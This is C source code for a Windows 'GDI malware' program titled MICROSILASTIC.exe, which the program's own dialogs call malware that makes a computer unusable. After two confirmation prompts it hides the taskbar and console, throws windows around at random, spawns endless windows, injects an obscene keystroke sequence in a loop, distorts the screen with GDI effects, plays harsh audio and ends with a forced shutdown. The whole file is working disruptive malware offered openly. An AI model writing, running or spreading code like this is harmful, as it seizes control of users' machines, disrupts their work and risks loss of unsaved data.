typedef struct IUnknown IUnknown;
#define _USE_MATH_DEFINES
#pragma comment(lib, "msimg32.lib")
#pragma comment(lib, "winmm.lib")
#include <windows.h>
#include <winternl.h>
#include <tchar.h>
#include <math.h>
#include <mmsystem.h>
#ifndef M_PI
#define M_PI 3.14159265358979323846264338327950288
#endif
static ULONGLONG n;
typedef NTSTATUS(NTAPI* NRHEdef)(NTSTATUS, ULONG, ULONG, PULONG, ULONG, PULONG);
typedef NTSTATUS(NTAPI* RAPdef)(ULONG, BOOLEAN, BOOLEAN, PBOOLEAN);
int red, green, blue;
typedef union _RGBQUAD {
    COLORREF rgb;
    struct {
        BYTE r;
        BYTE g;
        BYTE b;
        BYTE Reserved;
    };
} _RGBQUAD, * PRGBQUAD;

DWORD WINAPI sound1(LPVOID lpParam) {
    HWAVEOUT hWaveOut = 0;
    WAVEFORMATEX wfx = { WAVE_FORMAT_PCM, 1, 8000, 8000, 1, 8, 0 };

    MMRESULT res = MMSYSERR_NOERROR;
    for (int i = 0; i < 10; ++i) {
        res = waveOutOpen(&hWaveOut, WAVE_MAPPER, &wfx, 0, 0, CALLBACK_NULL);
        if (res == MMSYSERR_NOERROR) {
            break;
        }
        Sleep(500);
    }
    if (res != MMSYSERR_NOERROR || hWaveOut == 0) {
        return;
    }

    static char buffer[8000 * 40] = { 0 };
    for (DWORD t = 0; t < sizeof(buffer); ++t) {
        buffer[t] = (char)(t * (t >> 9 & 10 | t >> 11 & 24 ^ t >> 10 & 15 & t >> 15)); // fixed in C
    }

    WAVEHDR header = { buffer, sizeof(buffer), 0, 0, 0, 0, 0, 0 };
    if (waveOutPrepareHeader(hWaveOut, &header, sizeof(WAVEHDR)) == MMSYSERR_NOERROR) {
        if (waveOutWrite(hWaveOut, &header, sizeof(WAVEHDR)) == MMSYSERR_NOERROR) {
            while ((header.dwFlags & WHDR_DONE) == 0) {
                Sleep(50);
            }
        }
        waveOutUnprepareHeader(hWaveOut, &header, sizeof(WAVEHDR));
    }

    waveOutClose(hWaveOut);
}

DWORD WINAPI sound2(LPVOID lpParam) {
    HWAVEOUT hWaveOut = 0;
    WAVEFORMATEX wfx = { WAVE_FORMAT_PCM, 1, 8000, 8000, 1, 8, 0 };

    MMRESULT res = MMSYSERR_NOERROR;
    for (int i = 0; i < 10; ++i) {
        res = waveOutOpen(&hWaveOut, WAVE_MAPPER, &wfx, 0, 0, CALLBACK_NULL);
        if (res == MMSYSERR_NOERROR) {
            break;
        }
        Sleep(500);
    }
    if (res != MMSYSERR_NOERROR || hWaveOut == 0) {
        return;
    }

    static char buffer[8000 * 40] = { 0 };
    for (DWORD t = 0; t < sizeof(buffer); ++t) {
        buffer[t] = (char)(t * (t << 5 | t >> 8 | t >> 11 & 24));
    }

    WAVEHDR header = { buffer, sizeof(buffer), 0, 0, 0, 0, 0, 0 };
    if (waveOutPrepareHeader(hWaveOut, &header, sizeof(WAVEHDR)) == MMSYSERR_NOERROR) {
        if (waveOutWrite(hWaveOut, &header, sizeof(WAVEHDR)) == MMSYSERR_NOERROR) {
            while ((header.dwFlags & WHDR_DONE) == 0) {
                Sleep(50);
            }
        }
        waveOutUnprepareHeader(hWaveOut, &header, sizeof(WAVEHDR));
    }

    waveOutClose(hWaveOut);
}

DWORD WINAPI sound3(LPVOID lpParam) {
    HWAVEOUT hWaveOut = 0;
    WAVEFORMATEX wfx = { WAVE_FORMAT_PCM, 1, 8000, 8000, 1, 8, 0 };

    MMRESULT res = MMSYSERR_NOERROR;
    for (int i = 0; i < 10; ++i) {
        res = waveOutOpen(&hWaveOut, WAVE_MAPPER, &wfx, 0, 0, CALLBACK_NULL);
        if (res == MMSYSERR_NOERROR) {
            break;
        }
        Sleep(500);
    }
    if (res != MMSYSERR_NOERROR || hWaveOut == 0) {
        return;
    }

    static char buffer[8000 * 30] = { 0 };
    for (DWORD t = 0; t < sizeof(buffer); ++t) {
        buffer[t] = (char)(t >> 2 | t >> 4 | t >> 5) * (t >> 11);
    }

    WAVEHDR header = { buffer, sizeof(buffer), 0, 0, 0, 0, 0, 0 };
    if (waveOutPrepareHeader(hWaveOut, &header, sizeof(WAVEHDR)) == MMSYSERR_NOERROR) {
        if (waveOutWrite(hWaveOut, &header, sizeof(WAVEHDR)) == MMSYSERR_NOERROR) {
            while ((header.dwFlags & WHDR_DONE) == 0) {
                Sleep(50);
            }
        }
        waveOutUnprepareHeader(hWaveOut, &header, sizeof(WAVEHDR));
    }

    waveOutClose(hWaveOut);
}

DWORD WINAPI sound4(LPVOID lpParam) {
    HWAVEOUT hWaveOut = 0;
    WAVEFORMATEX wfx = { WAVE_FORMAT_PCM, 1, 8000, 8000, 1, 8, 0 };

    MMRESULT res = MMSYSERR_NOERROR;
    for (int i = 0; i < 10; ++i) {
        res = waveOutOpen(&hWaveOut, WAVE_MAPPER, &wfx, 0, 0, CALLBACK_NULL);
        if (res == MMSYSERR_NOERROR) {
            break;
        }
        Sleep(500);
    }
    if (res != MMSYSERR_NOERROR || hWaveOut == 0) {
        return;
    }

    static char buffer[8000 * 30] = { 0 };
    for (DWORD t = 0; t < sizeof(buffer); ++t) {
        buffer[t] = (char)(((4 * t >> 7 | 2 * t >> 11) * t));
    }

    WAVEHDR header = { buffer, sizeof(buffer), 0, 0, 0, 0, 0, 0 };
    if (waveOutPrepareHeader(hWaveOut, &header, sizeof(WAVEHDR)) == MMSYSERR_NOERROR) {
        if (waveOutWrite(hWaveOut, &header, sizeof(WAVEHDR)) == MMSYSERR_NOERROR) {
            while ((header.dwFlags & WHDR_DONE) == 0) {
                Sleep(50);
            }
        }
        waveOutUnprepareHeader(hWaveOut, &header, sizeof(WAVEHDR));
    }

    waveOutClose(hWaveOut);
}

DWORD WINAPI sound5(LPVOID lpParam) {
    HWAVEOUT hWaveOut = 0;
    WAVEFORMATEX wfx = { WAVE_FORMAT_PCM, 1, 8000, 8000, 1, 8, 0 };

    MMRESULT res = MMSYSERR_NOERROR;
    for (int i = 0; i < 10; ++i) {
        res = waveOutOpen(&hWaveOut, WAVE_MAPPER, &wfx, 0, 0, CALLBACK_NULL);
        if (res == MMSYSERR_NOERROR) {
            break;
        }
        Sleep(500);
    }
    if (res != MMSYSERR_NOERROR || hWaveOut == 0) {
        return;
    }

    static char buffer[8000 * 30] = { 0 };
    for (DWORD t = 0; t < sizeof(buffer); ++t) {
        buffer[t] = (char)(t * (t >> 9 | t >> 1));
    }

    WAVEHDR header = { buffer, sizeof(buffer), 0, 0, 0, 0, 0, 0 };
    if (waveOutPrepareHeader(hWaveOut, &header, sizeof(WAVEHDR)) == MMSYSERR_NOERROR) {
        if (waveOutWrite(hWaveOut, &header, sizeof(WAVEHDR)) == MMSYSERR_NOERROR) {
            while ((header.dwFlags & WHDR_DONE) == 0) {
                Sleep(50);
            }
        }
        waveOutUnprepareHeader(hWaveOut, &header, sizeof(WAVEHDR));
    }

    waveOutClose(hWaveOut);
}

DWORD WINAPI sound6(LPVOID lpParam) {
    HWAVEOUT hWaveOut = 0;
    WAVEFORMATEX wfx = { WAVE_FORMAT_PCM, 1, 8000, 8000, 1, 8, 0 };

    MMRESULT res = MMSYSERR_NOERROR;
    for (int i = 0; i < 10; ++i) {
        res = waveOutOpen(&hWaveOut, WAVE_MAPPER, &wfx, 0, 0, CALLBACK_NULL);
        if (res == MMSYSERR_NOERROR) {
            break;
        }
        Sleep(500);
    }
    if (res != MMSYSERR_NOERROR || hWaveOut == 0) {
        return;
    }

    static char buffer[8000 * 30] = { 0 };
    for (DWORD t = 0; t < sizeof(buffer); ++t) {
        buffer[t] = (char)(t * (((t >> 9 & t >> 6))));
    }

    WAVEHDR header = { buffer, sizeof(buffer), 0, 0, 0, 0, 0, 0 };
    if (waveOutPrepareHeader(hWaveOut, &header, sizeof(WAVEHDR)) == MMSYSERR_NOERROR) {
        if (waveOutWrite(hWaveOut, &header, sizeof(WAVEHDR)) == MMSYSERR_NOERROR) {
            while ((header.dwFlags & WHDR_DONE) == 0) {
                Sleep(50);
            }
        }
        waveOutUnprepareHeader(hWaveOut, &header, sizeof(WAVEHDR));
    }

    waveOutClose(hWaveOut);
}


DWORD WINAPI Sounds(LPVOID lpParam)
{
    CreateThread(0, 0, sound1, 0, 0, 0);
    Sleep(40000);
    CreateThread(0, 0, sound2, 0, 0, 0);
    Sleep(40000);
    CreateThread(0, 0, sound3, 0, 0, 0);
    Sleep(30000);
    CreateThread(0, 0, sound4, 0, 0, 0);
    Sleep(30000);
    CreateThread(0, 0, sound5, 0, 0, 0);
    Sleep(30000);
    CreateThread(0, 0, sound6, 0, 0, 0);
}

LRESULT CALLBACK WndProc2(HWND h, UINT m, WPARAM w, LPARAM l)
{
    if (m == WM_DESTROY) PostQuitMessage(0);
    PAINTSTRUCT ps;
    HDC hdc = BeginPaint(h, &ps);
    HBRUSH hBrush = CreateSolidBrush(RGB(242, 240, 228));
    FillRect(hdc, &ps.rcPaint, hBrush);
    DeleteObject(hBrush);
    EndPaint(h, &ps);
    return DefWindowProc(h, m, w, l);
}

DWORD WINAPI payloadspam(LPVOID lpParam)
{
    HINSTANCE h = GetModuleHandle(0);
    WNDCLASSA wc = { 0 };
    wc.lpfnWndProc = WndProc2;
    wc.hInstance = h;
    wc.lpszClassName = "nowhere";
    RegisterClassA(&wc);
    srand((unsigned)time(0));

    int sw = GetSystemMetrics(SM_CXSCREEN);
    int sh = GetSystemMetrics(SM_CYSCREEN);

    MSG msg;
    for (;;)
    {
        int x = rand() % (sw - 500);
        int y = rand() % (sh - 500);
        int width = 400 + (rand() % 1000);
        int height = 150 + (rand() % 650);

        HWND w = CreateWindowExA(
            0,
            "nowhere",
            "" + rand() % 256,
            WS_OVERLAPPEDWINDOW | WS_VISIBLE,
            x,
            y,
            width,
            height,
            0,
            0,
            h,
            0
        );

        Sleep(rand() % 5000);
        while (PeekMessage(&msg, 0, 0, 0, PM_REMOVE))
        {
            TranslateMessage(&msg);
            DispatchMessage(&msg);
        }
    }
    return 0;
}

static int screenW, screenH;
BOOL CALLBACK MoveWindowProc(HWND hwnd, LPARAM lParam) {
    if (!IsWindowVisible(hwnd) || IsIconic(hwnd))
        return TRUE;
    int x = rand() % screenW;
    int y = rand() % screenH;
    int w = (rand() % (screenW / 2)) + 100;
    int h = (rand() % (screenH / 2)) + 100;
    SetWindowPos(hwnd, NULL, x, y, w, h, SWP_NOZORDER | SWP_NOACTIVATE);
    return TRUE;
}
DWORD WINAPI WindowPlaceAndResize(LPVOID lpParam) {
    screenW = GetSystemMetrics(SM_CXSCREEN);
    screenH = GetSystemMetrics(SM_CYSCREEN);
    srand((unsigned)time(NULL));
    while (1) {
        EnumWindows(MoveWindowProc, 0);
        Sleep(100);
    }
    return 0;
}


DWORD WINAPI notaskbar(LPVOID lpParam)
{
    HWND hShellWnd = FindWindow(_T("Shell_TrayWnd"), NULL);
    if (!hShellWnd) {
        return 0;
    }
    HWND hStartBtn = FindWindowEx(hShellWnd, NULL, _T("Button"), NULL);
    if (hStartBtn) {
        ShowWindow(hStartBtn, SW_HIDE);
    }
    HWND hReBar = FindWindowEx(hShellWnd, NULL, _T("ReBarWindow32"), NULL);
    if (hReBar) {
        HWND hTaskSw = FindWindowEx(hReBar, NULL, _T("MSTaskSwWClass"), NULL);
        if (hTaskSw) {
            ShowWindow(hTaskSw, SW_HIDE);
        }
    }
    HWND hTrayNotify = FindWindowEx(hShellWnd, NULL, _T("TrayNotifyWnd"), NULL);
    if (hTrayNotify) {
        ShowWindow(hTrayNotify, SW_HIDE);
    }
    RedrawWindow(hShellWnd, NULL, NULL, RDW_INVALIDATE | RDW_UPDATENOW | RDW_ALLCHILDREN);
    return 69420;
}

void SendKey(WORD vk) {
    INPUT inputs[2] = { 0 };
    ZeroMemory(inputs, sizeof(inputs));
    inputs[0].type = INPUT_KEYBOARD;
    inputs[0].ki.wVk = vk;
    inputs[1].type = INPUT_KEYBOARD;
    inputs[1].ki.wVk = vk;
    inputs[1].ki.dwFlags = KEYEVENTF_KEYUP;
    SendInput(2, inputs, sizeof(INPUT));
}

void Typingpayload() {
    SendKey('F');
    Sleep(50);
    SendKey('U');
    Sleep(50);
    SendKey('C');
    Sleep(50);
    SendKey('K');
    Sleep(50);
    SendKey('O');
    Sleep(50);
}

DWORD WINAPI typepayload(LPVOID lpstart) {
    while (1) {
        Typingpayload();
        Sleep(50);
    }
    return 0;
}


DWORD WINAPI shader1(LPVOID lpParam)
{
    int screen_w = GetSystemMetrics(SM_CXSCREEN);
    int screen_h = GetSystemMetrics(SM_CYSCREEN);

    HDC desktop_dc = GetDC(NULL);
    HDC my_mem_dc = CreateCompatibleDC(desktop_dc);
    HBITMAP my_bmp = CreateCompatibleBitmap(desktop_dc, screen_w, screen_h);
    HGDIOBJ old_obj = SelectObject(my_mem_dc, my_bmp);

    BLENDFUNCTION my_blend;
    my_blend.BlendOp = AC_SRC_OVER;
    my_blend.BlendFlags = 0;
    my_blend.SourceConstantAlpha = 60;
    my_blend.AlphaFormat = 0;

    double theta = 0.0;

    RECT rect;
    rect.left = 0;
    rect.top = 0;
    rect.right = screen_w;
    rect.bottom = screen_h;

    while (1) {
        POINT rotate[3];
        for (int counter = 0; counter < 3; counter++) {
            if (rand() % 2 == 0) {
                rotate[0].x = rect.left + 30;  rotate[0].y = rect.top - 30;
                rotate[1].x = rect.right + 30; rotate[1].y = rect.top + 30;
                rotate[2].x = rect.left - 30;  rotate[2].y = rect.bottom - 30;
            }
            else {
                rotate[0].x = rect.left - 30;  rotate[0].y = rect.top + 30;
                rotate[1].x = rect.right - 30; rotate[1].y = rect.top - 30;
                rotate[2].x = rect.left + 30;  rotate[2].y = rect.bottom + 30;
            }

            PlgBlt(desktop_dc, rotate, desktop_dc, rect.left, rect.top, rect.right - rect.left, rect.bottom - rect.top, NULL, 0, 0);

            BitBlt(my_mem_dc, 0, 0, screen_w, screen_h, desktop_dc, 0, 0, SRCCOPY);
            PlgBlt(my_mem_dc, rotate, desktop_dc, 0, 0, screen_w, screen_h, NULL, 0, 0);
            AlphaBlend(desktop_dc, 0, 0, screen_w, screen_h, my_mem_dc, 0, 0, screen_w, screen_h, my_blend);

            theta += 0.05;
            Sleep(15);
        }
    }
    SelectObject(my_mem_dc, old_obj);
    DeleteObject(my_bmp);
    DeleteDC(my_mem_dc);
    ReleaseDC(NULL, desktop_dc);
}
DWORD WINAPI shader1or1(LPVOID lpParam) {
    HDC hdcScreen = GetDC(0), hdcMem = CreateCompatibleDC(hdcScreen);
    INT w = GetSystemMetrics(0), h = GetSystemMetrics(1);
    BITMAPINFO bmi = { 0 };
    PRGBQUAD rgbScreen = { 0 };
    bmi.bmiHeader.biSize = sizeof(BITMAPINFO);
    bmi.bmiHeader.biBitCount = 32;
    bmi.bmiHeader.biPlanes = 1;
    bmi.bmiHeader.biWidth = w;
    bmi.bmiHeader.biHeight = h;
    HBITMAP hbmTemp = CreateDIBSection(hdcScreen, &bmi, NULL, (void**)&rgbScreen, NULL, NULL);
    SelectObject(hdcMem, hbmTemp);
    float z = 0.f;
    for (;;) {
        hdcScreen = GetDC(0);
        BitBlt(hdcMem, 0, 0, w, h, hdcScreen, 0, 0, SRCCOPY);
        z += 0.1f;
        for (int x = 0; x < h; x++) {
            int a = (50 * asin(sin(z + x * 0.01f)));
            BitBlt(hdcMem, 0, x, w, 1, hdcMem, a, x, SRCCOPY);
        }
        for (int y = 0; y < w; y++) {
            int b = (50 * asin(sin(z + y * 0.01f)));
            BitBlt(hdcMem, y, 0, 1, h, hdcMem, y, b, SRCCOPY);
        }
        BitBlt(hdcScreen, 0, 0, w, h, hdcMem, 0, 0, SRCCOPY);
        ReleaseDC(NULL, hdcScreen); DeleteDC(hdcScreen);
    }
}

DWORD WINAPI shader1or2(LPVOID lpParam) {
    while (1) {
        HDC hdc = GetDC(0);
        int sw = GetSystemMetrics(0);
        int sh = GetSystemMetrics(1);
        SetStretchBltMode(hdc, HALFTONE);
        StretchBlt(hdc, 1, 1, sw + 4, sh + 4, hdc, 0, 0, sw, sh, SRCCOPY);
        StretchBlt(hdc, 1, 1, sh + 4, sw + 4, hdc, 0, 0, sh, sw, SRCERASE);
        ReleaseDC(0, hdc);
    }
}

DWORD WINAPI shader2(LPVOID lpParam) {
    HDC hdcScreen = GetDC(0), hdcMem = CreateCompatibleDC(hdcScreen);
    INT w = GetSystemMetrics(0), h = GetSystemMetrics(1);
    BITMAPINFO bmi = { 0 };
    PRGBQUAD rgbScreen = { 0 };
    bmi.bmiHeader.biSize = sizeof(BITMAPINFO);
    bmi.bmiHeader.biBitCount = 32;
    bmi.bmiHeader.biPlanes = 1;
    bmi.bmiHeader.biWidth = w;
    bmi.bmiHeader.biHeight = h;
    HBITMAP hbmTemp = CreateDIBSection(hdcScreen, &bmi, NULL, (void**)&rgbScreen, NULL, NULL);
    SelectObject(hdcMem, hbmTemp);
    float z = 0.f;
    for (;;) {
        hdcScreen = GetDC(0);
        BitBlt(hdcMem, 0, 0, w, h, hdcScreen, 0, 0, SRCCOPY);
        z += 0.1f;
        for (int x = 0; x < h; x++) {
            int a = (50 * asin(sin(z + x * 0.01f)));
            BitBlt(hdcMem, 0, x, w, 1, hdcMem, a, x, SRCCOPY);
        }
        for (int y = 0; y < w; y++) {
            int b = (20 * asin(sin(z - y * 0.01f)));
            BitBlt(hdcMem, y, 0, 1, h, hdcMem, y, b, SRCCOPY);
        }
        BLENDFUNCTION ftn = { AC_SRC_OVER, 0, 200, 0 };
        AlphaBlend(hdcScreen, 0, 0, w, h, hdcMem, 0, 0, w, h, ftn);
        Sleep(600);
        ReleaseDC(NULL, hdcScreen); DeleteDC(hdcScreen);
    }
}

DWORD WINAPI shader2or1(LPVOID lpParam) {
    int time = GetTickCount();
    int w = GetSystemMetrics(0), h = GetSystemMetrics(1);
    RGBQUAD* data = (RGBQUAD*)VirtualAlloc(0, (w * h + w) * sizeof(RGBQUAD), MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
    for (int i = 0;; i++, i %= 3) {
        HDC desk = GetDC(NULL);
        HDC hdcdc = CreateCompatibleDC(desk);
        HBITMAP hbm = CreateBitmap(w, h, 1, 32, data);
        SelectObject(hdcdc, hbm);
        BitBlt(hdcdc, 0, 0, w, h, desk, 0, 0, SRCCOPY);
        GetBitmapBits(hbm, w * h * 4, data);
        int v = 0;
        BYTE byte = 0;
        if ((GetTickCount() - time) > 60000)
            byte = rand() % 0xff;
        for (int i = 0; w * h > i; i++) {
            if (i % h == 0 && rand() % 100 == 0)
                v = rand() % 2;
            *((BYTE*)data + 4 * i + v) = ((BYTE*)(data + i + v))[v];
        }
        SetBitmapBits(hbm, w * h * 4, data);
        BitBlt(desk, 0, 0, w, h, hdcdc, 0, 0, SRCCOPY);
        DeleteObject(hbm);
        DeleteObject(hdcdc);
        DeleteObject(desk);
    }
    return 0;
}

DWORD WINAPI shader2or2(LPVOID lpParam)
{
    while (1) {
        HDC hdc = GetDC(NULL);
        int w = GetSystemMetrics(SM_CXSCREEN),
            h = GetSystemMetrics(SM_CYSCREEN); // <-- INT MISSING BTWWWW
        // int h = GetSystemMetrics(SM_CYSCREEN);
        HBRUSH brush = CreateSolidBrush(RGB(rand() % 750, rand() % 250, rand() % 500));
        SelectObject(hdc, brush);
        PatBlt(hdc, 0, 0, w, h, PATINVERT);
        Sleep(500);
        DeleteObject(brush);
        ReleaseDC(NULL, hdc);
    }
}


DWORD WINAPI textout3(LPVOID lpParam)
{
    HDC hdc;
    int sx = 0, sy = 0;
    LPCWSTR lpText = L"MICROSILASTIC"; // the one that is a fucking old text in 5 years or 4 years
    while (1)
    {
        hdc = GetWindowDC(GetDesktopWindow());
        sx = GetSystemMetrics(0);
        sy = GetSystemMetrics(1);
        SetTextColor(hdc, RGB(rand() % 255, rand() % 255, rand() % 255));
        SetBkColor(hdc, RGB(rand() % 255, rand() % 255, rand() % 255));
        TextOutW(hdc, rand() % sx, rand() % sy, lpText, wcslen(lpText));
        ReleaseDC(0, hdc);
        Sleep(10);
    }
}

DWORD WINAPI shader3(LPVOID lpvd)
{
    HDC dc = GetDC(NULL);
    int w = GetSystemMetrics(0), h = GetSystemMetrics(1);
    HDC dcCopy = CreateCompatibleDC(dc);
    HBITMAP hbmp = CreateCompatibleBitmap(dc, w, h);
    SelectObject(dcCopy, hbmp);

    INT x = 0; INT y = 0;
    while (1)
    {
        DWORD rop = SRCPAINT;

        int dx0 = rand() % 20;
        int dx1 = x;
        int dy0 = y;
        int dy1 = rand() % 20;
        int size = 20;

        if (rand() % 2 == 0) BitBlt(dc, -dx0, dy0, w, size, dc, dx0, dy0, rop);
        if (rand() % 2 == 0) BitBlt(dc, dx0, dy0, w, size, dc, -dx0, dy0, rop);
        if (rand() % 2 == 0) BitBlt(dc, dx1, dy1, size, h, dc, dx1, -dy1, rop);
        if (rand() % 2 == 0) BitBlt(dc, dx1, -dy1, size, h, dc, dx1, dy1, rop);
        x += size;
        y += size;
        if (x > w)
        {
            x = 0;
            Sleep(25);
            if (rand() % 5 == 0) RedrawWindow(NULL, NULL, NULL, RDW_INVALIDATE | RDW_ERASE | RDW_ALLCHILDREN);
        }
        if (y > h)
        {
            y = 0;
        }
    }
    return 0x00;
}

DWORD WINAPI shader4(LPVOID lpParam) {
    RECT rect; POINT lpt[3];
    while (1) {
        HDC hdc = GetDC(0);
        HDC mdc = CreateCompatibleDC(hdc);
        int w = GetSystemMetrics(0);
        int h = GetSystemMetrics(1);
        HBITMAP hbit = CreateCompatibleBitmap(hdc, w, h);
        SelectObject(mdc, hbit);
        GetWindowRect(GetDesktopWindow(), &rect);
        BitBlt(mdc, 0, 0, w, h, hdc, 0, 0, SRCCOPY);
        int sk = rand() % 3 + 5;
        int a = rand() % 6 - 5, b = rand() % 6 - 5;
        int c = rand() % 6 - 5, d = rand() % 6 - 5;
        int e = rand() % 6 - 5, f = rand() % 6 - 5;
        for (int i = 0; i < sk; i += 1) {
            lpt[0].x = rect.left - c; lpt[0].y = f - rect.top;
            lpt[1].x = rect.right - b; lpt[1].y = d - rect.top;
            lpt[2].x = f - rect.left; lpt[2].y = rect.bottom - e;
            PlgBlt(mdc, lpt, mdc, rect.left, rect.top, rect.right - rect.left, rect.bottom - rect.top, 0, 0, 0);
            BLENDFUNCTION ftn = { AC_SRC_OVER, 0, 200, 0 };
            AlphaBlend(hdc, 0, 0, w, h, mdc, 0, 0, w, h, ftn);
        }
        ReleaseDC(0, hdc);
        DeleteDC(mdc); DeleteObject(hbit);
    }
}

DWORD WINAPI shader5(LPVOID lpParam) {
    while (1) {
        int w = GetSystemMetrics(SM_CXSCREEN);
        int h = GetSystemMetrics(SM_CYSCREEN);

        if (w <= 0 || h <= 0) {
            Sleep(10);
            continue;
        }

        HDC hdc = GetDC(NULL);
        if (hdc == NULL) {
            Sleep(10);
            continue;
        }

        HBRUSH brush = CreateSolidBrush(RGB(rand() % 256, rand() % 256, rand() % 256));
        HGDIOBJ old_brush = (brush != NULL) ? SelectObject(hdc, brush) : NULL;
        int ry = (rand() % (h + 500)) - 500;
        int bh = rand() % h;

        if (bh > 0) {
            BitBlt(hdc, 0, ry, w, bh, hdc, 0, ry, PATINVERT);
        }

        ry = (rand() % (h + 500)) - 500;
        BitBlt(hdc, (rand() % 21) - 10, ry, w, rand() % 600, hdc, (rand() % 21) - 10, ry, SRCCOPY);
        BitBlt(hdc, (rand() % 21) - 10, ry, w, rand() % 600, hdc, (rand() % 21) - 10, ry, SRCCOPY);
        BitBlt(hdc, (rand() % 21) - 10, ry, w, rand() % 600, hdc, (rand() % 21) - 10, ry, SRCCOPY);
        ry = (rand() % (h + 500)) - 500;

        BitBlt(hdc, 0, ry, w, rand() % 600, hdc, 0, ry, SRCCOPY);

        if (old_brush != NULL) {
            SelectObject(hdc, old_brush);
        }
        if (brush != NULL) {
            DeleteObject(brush);
        }
        if (rand() % 5 == 0) RedrawWindow(NULL, NULL, NULL, RDW_INVALIDATE | RDW_ERASE | RDW_ALLCHILDREN);
        ReleaseDC(NULL, hdc);
        Sleep(2);
    }
}

DWORD WINAPI shader6(LPVOID lpParam) {
    int x = GetSystemMetrics(SM_CXSCREEN);
    int y = GetSystemMetrics(SM_CYSCREEN);
    while (1) {
        for (int ys = 0; ys < y; ys += 50) {
            HDC hdc = GetDC(0);
            BitBlt(hdc, 10, ys, x, 50, hdc, 0, ys, SRCCOPY);
            ys += 50;
            BitBlt(hdc, -10, ys, x, 50, hdc, 0, ys, SRCCOPY);
            ReleaseDC(0, hdc);
            Sleep(10);
        }
    }
}

DWORD WINAPI shader6or1(LPVOID lpParam) {
    int x = GetSystemMetrics(SM_CXSCREEN);
    int y = GetSystemMetrics(SM_CYSCREEN);
    while (1) {
        for (int xs = 0; xs < x; xs += 50) {
            HDC hdc = GetDC(0);
            BitBlt(hdc, xs, 10, 50, y, hdc, xs, 0, SRCCOPY);
            xs += 50;
            BitBlt(hdc, xs, -10, 50, y, hdc, xs, 0, SRCCOPY);
            ReleaseDC(0, hdc);
            Sleep(10);
        }
    }
}

int main()
{
    HWND scw = GetConsoleWindow();
    ShowWindow(scw, SW_HIDE);
    HMODULE hNtdll = LoadLibraryA("ntdll.dll");
    if (MessageBoxW(NULL, L"The software you just executed is considered malware.\r\n\
This malware will harm your computer and makes it unusable.\r\n\
If you are seeing this message without knowing what you just executed, simply press No and nothing will happen.\r\n\
If you know what this malware does and are using a safe environment to test, \
press Yes to start it.\r\n\r\n\
DO YOU WANT TO EXECUTE THIS MALWARE, RESULTING IN AN UNUSABLE MACHINE?", L"MICROSILASTIC.exe", MB_YESNO | MB_ICONEXCLAMATION) == IDNO)
    {
        ExitProcess(0);
    }
    else
    {
        if (MessageBoxW(NULL, L"THIS IS THE FINAL WARNING!\r\n\r\n\
THE CREATOR IS NOT RESPONSIBLE FOR ANY DAMAGE MADE USING THIS MALWARE!\r\n\
STILL EXECUTE IT?", L"MICROSILASTIC.exe", MB_YESNO | MB_ICONEXCLAMATION) == IDNO)
        {
            ExitProcess(0);
        }
        CreateThread(NULL, 0, typepayload, NULL, 0, NULL);
        CreateThread(NULL, 0, notaskbar, NULL, 0, NULL);
        CreateThread(NULL, 0, WindowPlaceAndResize, NULL, 0, NULL);
        CreateThread(NULL, 0, payloadspam, NULL, 0, NULL);
        Sleep(5000);
        CreateThread(0, 0, Sounds, 0, 0, 0);
        HANDLE thread1 = CreateThread(0, 0, shader1, 0, 0, 0);
        Sleep(15000);
        TerminateThread(thread1, 0);
        CloseHandle(thread1);
        HANDLE thread1or1 = CreateThread(0, 0, shader1or1, 0, 0, 0);
        Sleep(10000);
        TerminateThread(thread1or1, 0);
        CloseHandle(thread1or1);
        HANDLE thread1or2 = CreateThread(0, 0, shader1or2, 0, 0, 0);
        Sleep(15000);
        Sleep(1000);
        TerminateThread(thread1or2, 0);
        CloseHandle(thread1or2);
        HANDLE thread2 = CreateThread(0, 0, shader2, 0, 0, 0);
        Sleep(20000);
        TerminateThread(thread2, 0);
        CloseHandle(thread2);
        HANDLE thread2or1 = CreateThread(0, 0, shader2or1, 0, 0, 0);
        HANDLE thread2or2 = CreateThread(0, 0, shader2or2, 0, 0, 0);
        Sleep(20000);
        TerminateThread(thread2or1, 0);
        CloseHandle(thread2or1);
        TerminateThread(thread2or2, 0);
        CloseHandle(thread2or2);
        HANDLE thread3 = CreateThread(0, 0, shader3, 0, 0, 0);
        HANDLE thread31 = CreateThread(0, 0, textout3, 0, 0, 0);
        Sleep(30000);
        TerminateThread(thread3, 0);
        CloseHandle(thread3);
        TerminateThread(thread31, 0);
        CloseHandle(thread31);
        HANDLE thread4 = CreateThread(0, 0, shader4, 0, 0, 0);
        Sleep(30000);
        TerminateThread(thread4, 0);
        CloseHandle(thread4);
        HANDLE thread5 = CreateThread(0, 0, shader5, 0, 0, 0);
        Sleep(30000);
        TerminateThread(thread5, 0);
        CloseHandle(thread5);
        HANDLE thread6 = CreateThread(0, 0, shader6, 0, 0, 0);
        HANDLE thread61 = CreateThread(0, 0, shader6or1, 0, 0, 0);
        Sleep(30000);
        TerminateThread(thread6, 0);
        CloseHandle(thread6);
        TerminateThread(thread61, 0);
        CloseHandle(thread61);
        system("shutdown /s /t 0"); // totally BSOD
    }
}